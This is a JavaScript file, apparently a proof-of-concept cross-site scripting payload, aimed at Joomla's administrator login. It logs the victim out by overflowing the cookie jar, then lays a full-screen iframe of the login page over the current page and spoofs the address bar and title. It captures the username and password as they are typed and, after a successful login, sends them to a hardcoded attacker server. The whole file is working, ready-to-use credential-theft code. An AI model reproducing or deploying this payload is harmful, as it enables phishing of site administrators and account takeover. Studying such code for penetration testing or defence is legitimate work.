function displayLogMsg(inputLogMsg) {
  function formatTime(inputTimeDigit, inputTotalDigits) {
    return String(inputTimeDigit).padStart(inputTotalDigits, 0);
  }
  let currentTime = new Date();
  let currentTimeHr = formatTime(currentTime.getHours(), 2);
  let currentTimeMin = formatTime(currentTime.getMinutes(), 2);
  let currentTimeSec = formatTime(currentTime.getSeconds(), 2);
  let currentTimeMsec = formatTime(currentTime.getMilliseconds(), 3);
  console.log('[' + `${currentTimeHr}:${currentTimeMin}:${currentTimeSec}.${currentTimeMsec}` + '] ' + inputLogMsg);
}
// STEP 1 - REMOVE UNREQUIRED HTML ELEMENTS FROM DOM (E.G. COOKIE CONSENT POPUP)
async function checkDom() {
  displayLogMsg('DOM ELEMENTS DELETED');
  return;
}
// STEP 2 - PREPARE EXPLOITATION CONTEXT (E.G. (RE)CONFIGURE COOKIES)
async function startPoc() {
  displayLogMsg('STARTING POC');
  // CLEAR COOKIE JAR - DISCONNECTS VICTIM USER FROM WEB APPLICATION (IF AUTHENTICATED; CLIENT-SIDE ONLY)
  cookieJarOverflow();
  return;
}
function cookieJarOverflow() {
  const cookieJarLimit = 400;        // ADJUST, IF REQUIRED
  const cookieNameBase = 'cookie';   // ADJUST, IF REQUIRED
  let cookiePostfixValid = '=a;';
  const cookiePostfixInvalid = '=a; expires=Thu, 01 Jan 1970 00:00:01 GMT;';
  if (location.protocol == 'https:') {
    cookiePostfixValid += ' Secure;';
  }
  function fillCookieJar(inputCookieJarLimit, inputCookiePostfix) {
    for(let index=0; index<inputCookieJarLimit; index++) {
      document.cookie = cookieNameBase + index + inputCookiePostfix;
    }
  }
  fillCookieJar(cookieJarLimit, cookiePostfixValid);
  fillCookieJar(cookieJarLimit, cookiePostfixInvalid);
  displayLogMsg('COOKIE JAR EMPTIED => GAINED UNAUTHENTICATED CONTEXT');
}
// STEP 3 - EXECUTE PAYLOAD (HIGH-LEVEL OVERVIEW)
async function executePayload() {
  // GET LOGIN PAGE TITLE
  getUriTitle(joomlaUriPathLogin)
    .then(result => {
      joomlaUriLoginTitle = result;
      displayLogMsg('LOGIN PAGE TITLE: ' + joomlaUriLoginTitle);
    })
    .then(result => {
      // SET WINDOW ADDRESS BAR TO LOGIN PAGE URI
      window.history.replaceState(null, null, joomlaUriLogin);
      displayLogMsg('SET WINDOW ADDRESS BAR TO LOGIN PAGE URI');
      // SET WINDOW TITLE TO LOGIN PAGE TITLE
      window.top.document.title = joomlaUriLoginTitle;
      displayLogMsg('SET WINDOW TITLE TO LOGIN PAGE TITLE');
      // LOAD LOGIN PAGE IN FULL SCREEN IFRAME
      addIframeToCurrPage();
    });
}
async function getUriTitle(inputUri) {
  return await fetch(inputUri)
    .then(response => response.text())
    .then(body => new DOMParser().parseFromString(body, 'text/html').title);
}
function addIframeToCurrPage() {
  const ifr = document.createElement('iframe');
  ifr.id = ifrId;
  ifr.setAttribute('src', joomlaUriLogin);
  ifr.style.position = 'fixed';
  ifr.style.left = '0px';
  ifr.style.top = '0px';
  ifr.style.width = '100%';
  ifr.style.height = '100%';
  ifr.style.border = '0';
  document.body.appendChild(ifr);
  displayLogMsg('CURRENT PAGE LAID OVER WITH LOGIN PAGE VIA IFRAME');
  // ADD EVENTLISTENER
  //   TRIGGER ONCE IFRAME FULLY LOADED
  ifr.addEventListener('load', () => {
    // [CASE] IFRAME DOCUMENT EXISTS
    if (ifr.contentDocument) {
      const iframeCurrentUri = ifr.contentWindow.location.href;
      // SET PARENT WINDOW ADDRESS BAR TO CURRENT URI OF IFRAME
      window.history.replaceState(null, null, iframeCurrentUri);
      displayLogMsg('PARENT WINDOW - CONTENT UPDATE - URI: ' + iframeCurrentUri);
      // SET PARENT WINDOW TITLE TO CURRENT TITLE OF IFRAME
      getUriTitle(iframeCurrentUri)
        .then(result => {
          window.top.document.title = result;
          displayLogMsg('PARENT WINDOW - CONTENT UPDATE - TITLE: ' + result);
        });
      // [CASE] INTERVAL MONITOR EXISTS
      if (intervalMonitor) {
        // STOP INTERVAL FROM REPEATING
        clearInterval(intervalMonitor);
        intervalMonitor = null;
        displayLogMsg('MONITORING USER ACTIVITY - STOP (UNAUTHENTICATED/AUTHENTICATED)');
      }
      // [CASE] USER IS NOT LOGGED IN
      if (!isUserLoggedIn) {
        // CHECK IF USER CAN ACCESS MANAGE USERS PAGE
        canUserAccessManageUsersPage().then(result => {
          // [CASE] USER CAN ACCESS MANAGE USERS PAGE (I.E. USER JUST SUCCESSFULLY LOGGED IN)
          if (result) {
            // SET USER STATUS TO LOGGED IN
            isUserLoggedIn = true;
            displayLogMsg('USER SUCCESSFULLY LOGGED IN');
            // EXFILTRATE CREDENTIALS
            exfilCreds();
          }
        });
        // [CASE] CURRENT URI OF IFRAME IS LOGIN PAGE
        if (iframeCurrentUri.split('?')[0] == joomlaUriLogin) {
          displayLogMsg('USER IS NOT LOGGED IN AND CURRENT URI OF IFRAME IS LOGIN PAGE');
          // KEEP MONITORING USER LOGIN INPUT ACTIVITY
          displayLogMsg('MONITOR USER ACTIVITY - START (UNAUTHENTICATED)');
          intervalMonitor = setInterval(() => {
            // GET HTML CONTENT OF IFRAME
            let ifrHtml = ifr.contentDocument;
            // [CASE] HTML OF IFRAME EXISTS (I.E. PAGE SUCCESSFULLY LOADED IN WEB BROWSER WITHIN IFRAME)
            if (ifrHtml) {
              getLoginCreds(ifrHtml);
            }
          }, 100);
        }
      }
      // [CASE] USER IS LOGGED IN
      else {
        displayLogMsg('USER IS LOGGED IN');
        // KEEP MONITORING USER LOGOUT ACTIVITY
        displayLogMsg('MONITOR USER ACTIVITY - START (AUTHENTICATED)');
        intervalMonitor = setInterval(() => {
          // CHECK IF USER CAN ACCESS MANAGE USERS PAGE
          canUserAccessManageUsersPage().then(result => {
            // [CASE] USER IS LOGGED IN AND USER CAN NOT ACCESS MANAGE USERS PAGE (I.E. USER JUST SUCCESSFULLY LOGGED OUT)
            if ((isUserLoggedIn) && (!result)) {
              // SET USER STATUS TO LOGGED OUT
              isUserLoggedIn = false;
              displayLogMsg('USER SUCCESSFULLY LOGGED OUT');
            }
          });
        }, 100);
      }
    }
  });
}
async function canUserAccessManageUsersPage() {
  return await fetch(joomlaUriPathManageUsers)
    .then(response => response.text().then(body => {
      const bodyHtml = new DOMParser().parseFromString(body, 'text/html');
      // USER IS AUTHENTICATED IF FOLLOWING STATEMENTS ARE TRUE REGARDING RESPONSE TO MANAGE USERS ENDPOINT:
      //   RESPONSE STATUS IS EQUAL TO 200
      //   RESPONSE HTML DOES CONTAIN STRING 'Users'
      //   RESPONSE HTML DOES NOT CONTAIN STRING 'Log in'
      return ((response.status == 200) && (bodyHtml.body.textContent.includes('Users')) && (!bodyHtml.body.textContent.includes('Log in')));
    }));
}
async function getLoginCreds(inputIfrHtml) {
  // [CASE] HTML ELEMENTS WITH USERNAME AND PASSWORD FIELDS EXIST IN IFRAME
  if ((inputIfrHtml.getElementById(usernameElementId)) && (inputIfrHtml.getElementById(passwordElementId))) {
    // GET STOLEN USERNAME
    stolenUsername = inputIfrHtml.getElementById(usernameElementId).value;
    // GET STOLEN PASSWORD
    stolenPassword = inputIfrHtml.getElementById(passwordElementId).value;
  }
  return;
}
async function exfilCreds() {
  displayLogMsg('EXFILTRATING CREDENTIALS: ' + stolenUsername + ':' + stolenPassword);
  await getUri(attVpsExfilCreds + '?user=' + encodeURIComponent(btoa(stolenUsername)) + '&pass=' + encodeURIComponent(btoa(stolenPassword)));
}
async function getUri(inputUri) {
  return await fetch(inputUri, { cache: 'no-store' }, { mode: 'no-cors' });
}
// HARDCODED VALUES
const attVpsExfilCreds = 'http://192.168.8.24/exfil';   // !!! CHANGE THIS !!!
const joomlaUriPathWebRoot = '/';                       // !!! CHANGE THIS !!!
const joomlaUriPathLogin = joomlaUriPathWebRoot + 'administrator/index.php';
const joomlaUriPathManageUsers = joomlaUriPathWebRoot + 'administrator/index.php?option=com_users&view=users';
const joomlaUriLogin = window.location.protocol + '//' + window.location.hostname + joomlaUriPathLogin;
let joomlaUriLoginTitle = '';
const ifrId = 'loginifr';
let usernameElementId = 'mod-login-username';
let passwordElementId = 'mod-login-password';
let stolenUsername = '';
let stolenPassword = '';
let isUserLoggedIn = false;
let intervalMonitor = null;
// START
checkDom()
  .then(result => startPoc())
  .then(result => executePayload());
// EoF
